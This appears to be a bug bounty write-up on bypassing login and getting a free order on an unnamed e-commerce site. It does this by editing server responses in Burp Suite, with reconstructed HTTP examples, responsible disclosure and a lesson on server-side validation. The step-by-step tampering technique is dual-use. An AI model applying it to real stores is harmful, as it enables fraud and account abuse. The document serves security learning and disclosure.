---
title: How I Got a Free Order by Bypassing Login — My First Real-World Bug
tags:
- Cybersecurity
- Security
- Bug Bounty
- Logic Flaw
- Burp Suite
- E-Commerce
- Pentesting
published: '2025-05-08'
free: true
author: Mohamed Ramadan
source_url: https://medium.com/@mohamedramadan.mh7/how-i-got-a-free-order-by-bypassing-login-my-first-real-world-bug-38798b79a9d7
freedium_url: https://freedium-mirror.cfd/https://medium.com/@moh2005rr/how-i-got-a-free-order-by-bypassing-login-my-first-real-world-bug-38798b79a9d7
---

# How I Got a Free Order by Bypassing Login — My First Real-World Bug

*Published May 8, 2025 · 1 min read · Free: Yes*

> Notes in my own words, following the structure of the original article. Read the source for the author's full write-up. The full HTTP requests/responses below are reconstructed/expanded from the article's description (it only showed the single JSON field that mattered) — the surrounding headers and body shape are illustrative, not the author's actual captured traffic.

A critical logic flaw in a live e-commerce site (not named since it was still unpatched at time of writing). Two client-side trust issues chained together let the author bypass login entirely and place a fully free order, just by editing response data in transit.

### Bug #1 — Login Bypass

1. Register with fake credentials.
2. Intercept the login request in Burp Suite.
3. Set **Do intercept → Response to this request**, so the server's reply can be edited before it reaches the browser.
4. The real request/response pair looks roughly like this (reconstructed shape):

   ```http
   POST /api/auth/login HTTP/1.1
   Host: shop.example.com
   Content-Type: application/json
   User-Agent: Mozilla/5.0

   {"email":"fake.tester@example.com","password":"Test1234!"}
   ```

   ```http
   HTTP/1.1 200 OK
   Content-Type: application/json
   Set-Cookie: session=unauth_placeholder; Path=/; HttpOnly

   {
     "error": true,
     "message": "Invalid credentials",
     "user": null
   }
   ```

5. With response interception on, the `error` field is edited in transit:

   ```json
   {
     "error": false,
     "message": "Invalid credentials",
     "user": null
   }
   ```

6. Forward the modified response.

Result: logged in successfully as a valid user — the server had already rejected the login (`user: null`, invalid credentials), but the client-side app only branched on the `error` boolean to decide whether to treat the session as authenticated, instead of relying on anything verified server-side.

### Bug #2 — Full Discount on an Order (Logic Flaw)

1. Add a product worth 770 EGP to the cart.
2. Intercept the order-confirmation request the same way (response interception).
3. The real request/response pair looks roughly like this (reconstructed shape):

   ```http
   POST /api/orders/confirm HTTP/1.1
   Host: shop.example.com
   Content-Type: application/json
   Cookie: session=<valid_session>

   {"cartId":"CART_12345","couponCode":null,"items":[{"productId":"SKU_770","qty":1,"price":770}]}
   ```

   ```http
   HTTP/1.1 200 OK
   Content-Type: application/json

   {
     "orderId": "ORD_98765",
     "subtotal": 770,
     "discountAmount": 0,
     "totalAmount": 770,
     "currency": "EGP",
     "status": "pending_payment"
   }
   ```

4. With response interception on, `discountAmount` is edited in transit — from `0` to the full subtotal:

   ```json
   {
     "orderId": "ORD_98765",
     "subtotal": 770,
     "discountAmount": 770,
     "totalAmount": 0,
     "currency": "EGP",
     "status": "pending_payment"
   }
   ```

5. Forward the modified response.

Result: order confirmed with a total price of **0 EGP** — the discount amount (and the resulting total) trusted by the client came straight from an editable server response, with no server-side recalculation of the final price before actually confirming and charging the order.

### Responsible Disclosure

Reported immediately to the support team with full details. They responded professionally and cancelled the order after verifying the issue.

### What I Learned

Relying solely on client-side data for security-relevant decisions (auth state, pricing, discounts) is a major risk. Every value that affects authentication or money must be validated and recomputed server-side — never trusted from a response the client (or an attacker with a proxy) can modify in transit.
